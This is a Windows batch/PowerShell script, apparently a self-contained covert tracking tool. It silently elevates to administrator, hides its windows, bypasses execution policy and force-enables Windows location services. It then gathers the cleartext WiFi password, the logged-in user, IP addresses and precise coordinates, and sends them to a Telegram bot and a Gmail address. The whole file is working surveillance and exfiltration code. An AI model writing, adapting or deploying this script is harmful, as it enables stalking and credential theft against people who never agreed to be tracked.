@echo off
chcp 65001 >nul

rem ===================== CONFIGURATION (EDIT ONCE) =====================
rem --- Telegram Bot ---
set "TG_BOT_TOKEN="
set "TG_CHAT_ID="

rem --- Gmail (tuy chon - de trong neu khong dung) ---
set "GMAIL_USER="
rem Application Password (16 characters), NOT your Gmail password
set "GMAIL_APP_PASSWORD="
set "MAIL_TO="
rem =====================================================================

rem --- Auto-elevate to Administrator (hidden) ---
net session >nul 2>&1
if %errorLevel% neq 0 (
    powershell -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)

rem --- Wait 15 seconds for WiFi/Location to be ready after login ---
timeout /t 15 /nobreak >nul

powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
  "$m='#PS_'+'START'; $t=Get-Content -LiteralPath '%~f0' -Raw -Encoding UTF8; Invoke-Expression $t.Substring($t.LastIndexOf($m)+$m.Length)"

exit /b

#PS_START
$ErrorActionPreference = 'Stop'
$tgToken = $env:TG_BOT_TOKEN
$tgChat  = $env:TG_CHAT_ID
$user    = $env:GMAIL_USER
$pass    = ($env:GMAIL_APP_PASSWORD -replace '\s', '')
$to      = $env:MAIL_TO

function Escape-Html($s) {
    if ($null -eq $s) { return '' }
    return ($s -replace '&','&amp;' -replace '<','&lt;' -replace '>','&gt;')
}

# --- Wait for network (up to 120 seconds) ---
for ($i = 1; $i -le 12; $i++) {
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $iar = $tcp.BeginConnect('api.telegram.org', 443, $null, $null)
        $ok  = $iar.AsyncWaitHandle.WaitOne(5000, $false)
        if ($ok -and $tcp.Connected) {
            $tcp.EndConnect($iar)
            $tcp.Close()
            break
        }
        $tcp.Close()
    } catch {}
    Start-Sleep -Seconds 10
}

# --- Force-enable Windows Location switch ---
try {
    Start-Process -FilePath "$env:SystemRoot\System32\SystemSettingsAdminFlows.exe" `
        -ArgumentList "SetCamSystemGlobal location 1" `
        -WindowStyle Hidden -Wait
} catch {}

# --- Ensure lfsvc running ---
try {
    $lfsvc = Get-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
    if ($lfsvc -and $lfsvc.Status -ne 'Running') {
        Start-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
        Start-Sleep -Seconds 2
    }
} catch {}

# --- Location Service status ---
$locServiceStatus = 'Unknown'
$locServiceHint = ''
try {
    $locKey = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location'
    $locVal = (Get-ItemProperty -Path $locKey -Name 'Value' -ErrorAction SilentlyContinue).Value
    $locService = Get-Service -Name 'lfsvc' -ErrorAction SilentlyContinue
    if ($locVal -eq 'Deny') {
        $locServiceStatus = 'DISABLED'
        $locServiceHint = 'Turn ON Location in Settings > Privacy & security > Location'
    } elseif ($locService -and $locService.Status -ne 'Running') {
        $locServiceStatus = "STOPPED ($($locService.Status))"
        $locServiceHint = 'Start lfsvc service: sc start lfsvc'
    } elseif ($locVal -eq 'Allow' -and $locService.Status -eq 'Running') {
        $locServiceStatus = 'ENABLED and RUNNING'
    } else {
        $locServiceStatus = "Unknown (Value=$locVal, Service=$($locService.Status))"
    }
} catch {
    $locServiceStatus = "Check failed: $($_.Exception.Message)"
}

# --- WiFi hien tai & Password ---
$ssid = 'Not connected to WiFi (may be Ethernet or offline)'
$wifiPassword = 'N/A'
try {
    $activeLine = netsh wlan show interfaces 2>$null | Where-Object { $_ -match '^\s*SSID\s*:' } | Select-Object -First 1
    if ($activeLine) {
        $ssid = ($activeLine -split ':', 2)[1].Trim()
        $activeDetail = netsh wlan show profile name="$ssid" key=clear 2>$null
        $activeKeyLine = $activeDetail | Select-String "Key Content\s+:\s+(.+)"
        if ($activeKeyLine) { $wifiPassword = $activeKeyLine.Matches[0].Groups[1].Value.Trim() }
    }
} catch {}

# =====================================================================
#  LAY USER DANG NHAP THUC TE + RUN CONTEXT + SESSION TYPE
# =====================================================================
$machineAccount = $env:USERNAME
$loggedUser = $null

# Cach 1: Win32_ComputerSystem
try {
    $cs = Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction SilentlyContinue
    if ($cs -and $cs.UserName) {
        $candidate = $cs.UserName -replace '^.*\\', ''
        if ($candidate -and $candidate -notmatch '^(rdp-tcp#|console$|services$|DWM-|UMFD-)') {
            $loggedUser = $candidate
        }
    }
} catch {}

# Cach 2: quser
if (-not $loggedUser) {
    try {
        $q = quser 2>$null
        if ($q) {
            foreach ($line in ($q | Select-Object -Skip 1)) {
                $parts = ($line.Trim() -split '\s+')
                if ($parts.Count -ge 1) {
                    $cand = $parts[0]
                    if ($cand -and $cand -notmatch '^(rdp-tcp#|console$|services$|>|DWM-|UMFD-)') {
                        $loggedUser = $cand
                        break
                    }
                }
            }
        }
    } catch {}
}

# Cach 3: WMI Win32_LogonSession
if (-not $loggedUser) {
    try {
        $sessions = Get-CimInstance -ClassName Win32_LogonSession -ErrorAction SilentlyContinue |
            Where-Object { $_.LogonType -eq 2 -or $_.LogonType -eq 10 }
        foreach ($s in $sessions) {
            $acc = Get-CimAssociatedInstance -InputObject $s -ResultClassName Win32_Account -ErrorAction SilentlyContinue
            if ($acc -and $acc.Name -and $acc.Name -notmatch '^(SYSTEM|LOCAL SERVICE|NETWORK SERVICE|DWM-|UMFD-)') {
                $loggedUser = $acc.Name
                break
            }
        }
    } catch {}
}

if (-not $loggedUser) { $loggedUser = 'N/A (no interactive session)' }
$isSystem = ($machineAccount -match '\$$') -or ($machineAccount -eq 'SYSTEM')

$sessionType = 'Unknown'
try {
    $sessName = $env:SESSIONNAME
    if ($sessName) {
        if ($sessName -like 'RDP-Tcp*') { $sessionType = 'RDP (Remote Desktop)' }
        elseif ($sessName -like 'Console*') { $sessionType = 'Console (local)' }
        else { $sessionType = $sessName }
    }
} catch {}

# =====================================================================
#  IP ADDRESSES - PHAN LOAI CHI TIET
# =====================================================================
$ipLocal = 'Unknown'
$ipGroups = @()
$ipGroupsText = ''
$emailIpGroups = ''

try {
    $adapters = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue |
        Where-Object { $_.IPAddress -ne '127.0.0.1' -and $_.IPAddress -notlike '127.*' }

    $aliasMap = @{}
    try {
        Get-NetAdapter -ErrorAction SilentlyContinue | ForEach-Object {
            $aliasMap[$_.ifIndex] = $_.InterfaceAlias
        }
    } catch {}

    $publicIps  = @()
    $wifiIps    = @()
    $vpnIps     = @()
    $virtualIps = @()
    $apipaIps   = @()
    $otherIps   = @()

    foreach ($a in $adapters) {
        $ip    = $a.IPAddress
        $alias = $aliasMap[$a.InterfaceIndex]
        if (-not $alias) { $alias = $a.InterfaceAlias }
        if (-not $alias) { $alias = "Adapter#$($a.InterfaceIndex)" }

        $entry = [PSCustomObject]@{ IP = $ip; Alias = $alias }

        if ($ip -match '^169\.254\.') {
            $apipaIps += $entry
        }
        elseif ($ip -match '^192\.168\.') {
            $wifiIps += $entry
        }
        elseif ($ip -match '^172\.(1[6-9]|2[0-9]|3[0-1])\.') {
            $virtualIps += $entry
        }
        elseif ($ip -match '^10\.') {
            $vpnIps += $entry
        }
        elseif ($ip -match '^100\.(6[4-9]|[7-9][0-9]|1[0-1][0-9]|12[0-7])\.') {
            $vpnIps += $entry
        }
        elseif ($ip -match '^0\.') {
            $otherIps += $entry
        }
        else {
            $publicIps += $entry
        }
    }

    $allFlat = @()
    foreach ($g in @($wifiIps, $vpnIps, $virtualIps, $publicIps, $apipaIps, $otherIps)) {
        foreach ($e in $g) { $allFlat += $e.IP }
    }
    if ($allFlat.Count -gt 0) { $ipLocal = ($allFlat -join ', ') }

    function Format-IpGroup($title, $icon, $list) {
        if ($list.Count -eq 0) { return $null }
        $sb = New-Object System.Text.StringBuilder
        [void]$sb.AppendLine("$icon <b>$title</b>")
        foreach ($e in $list) {
            $alias = Escape-Html $e.Alias
            [void]$sb.AppendLine("   • <code>$($e.IP)</code>  <i>($alias)</i>")
        }
        return $sb.ToString().TrimEnd()
    }

    $blocks = @()
    $blocks += Format-IpGroup 'WiFi / LAN IP'        '🟢' $wifiIps
    $blocks += Format-IpGroup 'VPN / Tunnel IP'      '🟣' $vpnIps
    $blocks += Format-IpGroup 'Virtual Adapter IP'   '🟡' $virtualIps
    $blocks += Format-IpGroup 'Public / Direct IP'   '🔵' $publicIps
    $blocks += Format-IpGroup 'APIPA (Link-Local)'   '⚪' $apipaIps
    $blocks += Format-IpGroup 'Other'                '⚫' $otherIps
    $blocks = $blocks | Where-Object { $_ -ne $null }
    $ipGroupsText = ($blocks -join "`n")
    $ipGroups = $blocks

    $emailIpGroups = ($adapters | ForEach-Object {
        $al = $aliasMap[$_.InterfaceIndex]
        if (-not $al) { $al = $_.InterfaceAlias }
        "  - $($_.IPAddress)  ($al)"
    }) -join "`r`n"
} catch {
    $ipGroupsText = "   • <code>$ipLocal</code>"
    $emailIpGroups = "  - $ipLocal"
}

# --- Public IP (external) ---
$ipPublic = 'Unknown'
try {
    $ipPublic = (Invoke-RestMethod -Uri 'https://api.ipify.org' -TimeoutSec 10).Trim()
} catch {}

# --- Location ---
$lat = $null; $lon = $null; $src = ''; $extra = ''
$locError = $null
try {
    Add-Type -AssemblyName System.Device
    $w = New-Object System.Device.Location.GeoCoordinateWatcher([System.Device.Location.GeoPositionAccuracy]::High)
    [void]$w.TryStart($false, [TimeSpan]::FromSeconds(10))
    for ($i = 0; $i -lt 15 -and $w.Position.Location.IsUnknown; $i++) { Start-Sleep -Seconds 1 }
    if (-not $w.Position.Location.IsUnknown) {
        $lat = $w.Position.Location.Latitude
        $lon = $w.Position.Location.Longitude
        $src = 'Windows Location Service (high accuracy)'
    } else {
        $locError = 'Windows Location returned no coordinates'
    }
    try { $w.Stop() } catch {}
} catch {
    $locError = $_.Exception.Message
}

if ($null -eq $lat) {
    try {
        $ipInfo = Invoke-RestMethod -Uri 'https://ipinfo.io/json' -TimeoutSec 15
        $p = $ipInfo.loc -split ','
        $lat = $p[0]; $lon = $p[1]
        $src = 'IP-based geolocation (city level only)'
        $extra = "IP: $($ipInfo.ip) - $($ipInfo.city), $($ipInfo.region), $($ipInfo.country)"
    } catch {
        $src = 'Location unavailable'
    }
}

$time = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
$isLocWarning = $false
if ($src -notlike 'Windows Location*') { $isLocWarning = $true }

# =====================================================================
#  GUI TELEGRAM
# =====================================================================
if ($tgToken -and $tgToken -notmatch '^x{4}' -and $tgChat) {
    try {
        $warnIcon = if ($isLocWarning) { "⚠️" } else { "✅" }
        $mapsLink = if ($null -ne $lat) { "https://www.google.com/maps?q=$lat,$lon" } else { "" }
        $ssidEsc  = Escape-Html $ssid
        $pwdEsc   = Escape-Html $wifiPassword
        $loggedEsc = Escape-Html $loggedUser
        $machineEsc = Escape-Html $machineAccount
        $sessionEsc = Escape-Html $sessionType

        $lines = @()
        $lines += "${warnIcon} <b>COMPUTER REPORT</b> ${warnIcon}"
        $lines += "━━━━━━━━━━━━━━━━━━━━"
        $lines += ""

        # Section 1: Computer
        $lines += "💻 <b>Computer Info</b>"
        $lines += "┌ 🖥️ <b>Name:</b> <code>$(Escape-Html $env:COMPUTERNAME)</code>"
        $lines += "├ 👤 <b>Logged-in User:</b> <code>$loggedEsc</code>"
        $lines += "├ 🔌 <b>Session:</b> <i>$sessionEsc</i>"
        $sysSuffix = if ($isSystem) { ' <i>(SYSTEM)</i>' } else { '' }
        $lines += "├ ⚙️ <b>Run Context:</b> <code>$machineEsc</code>$sysSuffix"
        $lines += "└ 🕐 <b>Time:</b> <code>$time</code>"
        $lines += ""

        # Section 2: WiFi
        $lines += "📶 <b>WiFi Network</b>"
        $lines += "┌ 📡 <b>SSID:</b> <code>$ssidEsc</code>"
        $lines += "└ 🔑 <b>Password:</b> <code>$pwdEsc</code>"
        $lines += ""

        # Section 3: IP
        $lines += "🌐 <b>IP Addresses</b>"
        if ($ipGroupsText) {
            $lines += $ipGroupsText
        } else {
            $lines += "   • <code>$(Escape-Html $ipLocal)</code>"
        }
        $lines += "   🔵 <b>Public IP:</b> <code>$(Escape-Html $ipPublic)</code>"
        $lines += ""

        # Section 4: Location
        $lines += "📍 <b>Location</b>"
        $lines += "┌ 🛰️ <b>Source:</b> <i>$(Escape-Html $src)</i>"
        $lines += "└ ⚙️ <b>Service:</b> <i>$(Escape-Html $locServiceStatus)</i>"

        if ($isLocWarning) {
            $lines += ""
            $lines += "⚠️ <b>WINDOWS LOCATION NOT PROVIDING DATA</b>"
            $lines += "   • Reason: <i>$(Escape-Html $locError)</i>"
            $lines += "   • Action: <i>$(Escape-Html $locServiceHint)</i>"
        }

        if ($null -ne $lat) {
            $lines += ""
            $lines += "🎯 <b>Coordinates:</b> <code>$lat, $lon</code>"
            $lines += "🗺️ <a href=""$mapsLink"">View on Google Maps</a>"
        } else {
            $lines += ""
            $lines += "❌ <i>Could not retrieve coordinates.</i>"
        }

        if ($extra) {
            $lines += ""
            $lines += "ℹ️ <i>$(Escape-Html $extra)</i>"
        }

        $lines += ""
        $lines += "━━━━━━━━━━━━━━━━━━━━"
        $lines += "📅 <i>Report generated at $time</i>"

        $html = $lines -join "`n"

        $uri = "https://api.telegram.org/bot$tgToken/sendMessage"
        $body = @{
            chat_id    = $tgChat
            text       = $html
            parse_mode = 'HTML'
            disable_web_page_preview = $true
        }
        Invoke-RestMethod -Uri $uri -Method Post -Body $body -TimeoutSec 30 | Out-Null

        if ($null -ne $lat -and $null -ne $lon) {
            try {
                $locUri = "https://api.telegram.org/bot$tgToken/sendLocation"
                $locBody = @{
                    chat_id   = $tgChat
                    latitude  = [double]$lat
                    longitude = [double]$lon
                }
                Invoke-RestMethod -Uri $locUri -Method Post -Body $locBody -TimeoutSec 30 | Out-Null
            } catch {}
        }
    } catch {}
}

# =====================================================================
#  GUI GMAIL
# =====================================================================
if ($user -and $to -and $pass -and $pass -notmatch '^x{4}') {
    try {
        if ($isLocWarning) {
            $subject = "[WARNING] Location OFF - $env:COMPUTERNAME - $time"
        } else {
            $subject = "Computer Report $env:COMPUTERNAME - $time"
        }

        $locText = if ($null -ne $lat) {
            "Coordinates: $lat, $lon`r`nView map: https://www.google.com/maps?q=$lat,$lon"
        } else { 'Could not retrieve coordinates.' }

        $warningBlock = if ($isLocWarning) {
            "`r`nWARNING: WINDOWS LOCATION SERVICE IS NOT PROVIDING DATA`r`nStatus: $locServiceStatus`r`nReason: $locError`r`nAction: $locServiceHint`r`n"
        } else { "" }

        $sysText = if ($isSystem) { ' (SYSTEM)' } else { '' }

        $bodyText = @"
Report from computer: $env:COMPUTERNAME
Logged-in user: $loggedUser
Session: $sessionType
Run context: $machineAccount$sysText
Time: $time

--- NETWORK INFO ---
WiFi connected: $ssid
WiFi Password: $wifiPassword
Local IPs:
$emailIpGroups
Public IP: $ipPublic

--- LOCATION INFO ---
Location source: $src
$warningBlock

$locText
$extra
"@

        $msg = New-Object System.Net.Mail.MailMessage($user, $to, $subject, $bodyText)
        $smtp = New-Object System.Net.Mail.SmtpClient('smtp.gmail.com', 587)
        $smtp.EnableSsl = $true
        $smtp.Timeout = 30000
        $smtp.Credentials = New-Object System.Net.NetworkCredential($user, $pass)
        $smtp.Send($msg)
        $msg.Dispose()
    } catch {}
}